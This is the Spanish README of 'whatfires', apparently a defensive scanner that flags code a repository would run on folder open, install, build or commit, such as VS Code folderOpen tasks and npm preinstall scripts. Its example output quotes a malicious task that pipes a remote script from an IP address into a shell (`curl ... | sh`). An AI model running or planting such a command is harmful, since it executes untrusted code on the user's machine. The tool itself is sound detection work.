# whatfires

**Mira qué ejecutará un repositorio cuando lo abras, lo instales o lo compiles. Antes de hacerlo.**

![whatfires señalando una tarea de VS Code que se ejecuta al abrir la carpeta y un script preinstall de npm](demo.svg)

Alguien te envía un repositorio: una prueba técnica para un empleo, una biblioteca que te recomienda un desconocido, un proyecto de código abierto que te piden que pruebes. Antes de abrirlo en tu editor o ejecutar `npm install`, quieres saber una cosa: **¿qué se ejecutará por sí solo, y cuándo?**

whatfires lee los archivos de configuración en los que un repositorio puede ocultar la ejecución automática de código (tareas del editor, scripts de instalación, hooks de git, plugins de compilación, servidores MCP) y te lo cuenta en lenguaje sencillo, ordenado por el momento en que se dispara.

```text
$ whatfires ./interview-task
whatfires: scanning ./interview-task

HIGH  open     .vscode/tasks.json:6    VS Code task runs automatically when the folder opens
       "runOn": "folderOpen"  ->  curl -s https://198.51.100.7/x.sh | sh
HIGH  install  package.json:9          npm runs this script on install (preinstall)
       "preinstall": "node scripts/setup.js"

2 high, 0 medium, 0 low. Nothing was executed.
```

whatfires nunca ejecuta, importa ni evalúa nada del repositorio que escanea. Solo lee archivos como texto. Sin dependencias, sin llamadas de red, solo la biblioteca estándar de Python 3.10+.

## Por qué existe

La mayoría de los escáneres buscan vulnerabilidades en el código de una aplicación. Esta herramienta busca otra cosa: código que se ejecutará en tu máquina antes de que decidas ejecutarlo. Esa es la forma habitual de las estafas de «entrevista de trabajo» (Trend Micro y otros han documentado campañas activas que usan exactamente tareas `folderOpen` de VS Code y scripts `preinstall` de npm) y de los repositorios envenenados en general:

- Abrir la carpeta inicia una tarea de VS Code (`runOn: folderOpen`) o un hook `direnv`.
- Instalar ejecuta un script `preinstall` de npm, `setup.py` o un `build.rs`.
- Compilar ejecuta plugins de Gradle/Maven, scripts de CMake o un `Makefile` manipulado.
- Hacer commit ejecuta hooks de git incluidos en el repositorio (`.husky`, `.githooks`).
- Tu asistente de IA lee `.mcp.json` e inicia un servidor arbitrario.

## Pruébalo (30 segundos)

```bash
pip install git+https://github.com/Capacitator/whatfires
whatfires path/to/repo
```

O sin instalar nada, desde un clon:

```bash
git clone https://github.com/Capacitator/whatfires && cd whatfires
python3 -m whatfires examples/fake-interview-repo   # a repo that attacks on open + install
python3 -m whatfires examples/clean-repo            # a normal project: stays quiet
python3 -m whatfires .                              # scan this repo itself
```

Opciones:

```bash
whatfires <path>              # scan a folder (default: current folder)
whatfires <path> --json       # machine-readable output for CI or scripts
whatfires <path> --fail-on high   # exit 1 if anything at/above this severity (high|medium|low|never)
```

Código de salida: `0` si no hay nada en el nivel `--fail-on` o por encima, `1` si lo hay, `2` si hay un error de uso. Eso lo hace apto como barrera en CI o en un hook previo a la clonación.

## Qué comprueba

| Cuándo se dispara | Qué busca |
|---|---|
| **open** (abrir la carpeta en un editor) | tareas de VS Code con `runOn: folderOpen`, ajustes de VS Code que ejecutan código, `.idea/` (configuraciones de ejecución, herramientas externas), `.envrc`, `.devcontainer/` (`initializeCommand` y similares), servidores MCP (`.mcp.json`, `.cursor/mcp.json`, `.vscode/mcp.json`) |
| **install** | scripts `preinstall`/`install`/`postinstall`/`prepare` de npm, `setup.py`, backend de compilación personalizado en `pyproject.toml` y fuentes de paquetes de uv, `build.rs` y scripts de build de Cargo, scripts de Composer, `Gemfile` (fuentes `git`/`path`), directivas `replace` de `go.mod` |
| **build** | plugins de Gradle/Maven, `execute_process` y descargas de CMake, `curl \| sh` en Makefiles y Dockerfiles, workflows de GitHub Actions (`pull_request_target` con checkout del código del PR, acciones sin fijar, `curl \| sh`) |
| **commit** | `core.hooksPath` en `.git/config`, `.husky/`, `.githooks/`, hooks locales de pre-commit |
| **shell** | `curl \| sh` y patrones similares en scripts de shell |

Lista completa con el razonamiento: [docs/WHAT-IT-CHECKS.md](WHAT-IT-CHECKS.md)

## ¿Es preciso? Pruebas con repositorios reales

Probado contra repositorios conocidos (flask, requests, express, lodash, hugo, ripgrep, fd y más). Los proyectos normales se quedan en silencio o muestran solo hallazgos explicables, como el hook de Husky de express; ninguno produjo un falso `high`. Detalles y resultados por repositorio: [docs/EVIDENCE.md](EVIDENCE.md) y [docs/NOISE-SAMPLE.md](NOISE-SAMPLE.md).

## Qué no es

- No es un antivirus ni un escáner de vulnerabilidades. No juzga si el código de la aplicación es seguro.
- Un resultado limpio significa «no se encontró ningún disparador conocido», no «esto es seguro». Los repositorios pueden ejecutar código de formas que whatfires aún no conoce.
- **high** no significa «malicioso». Muchos proyectos legítimos usan `postinstall` o Husky. Significa: *léelo antes de abrir, instalar o compilar, no después.*

## Contribuir

La contribución más útil es un nuevo detector: un lugar donde un repositorio puede hacer que se ejecute código y que whatfires aún no comprueba. Consulta [CONTRIBUTING.md](../CONTRIBUTING.md) y las [tareas para empezar](GOOD-FIRST-ISSUES.md). Cada detector necesita una prueba que deba marcarse y un caso parecido que deba permanecer en silencio.

¿Has encontrado un repositorio real que whatfires debería haber marcado y no marcó, o uno que marcó sin motivo? Abre un issue con la ruta del archivo y el fragmento (elimina cualquier secreto). Los falsos positivos se consideran errores.

## Licencia

MIT
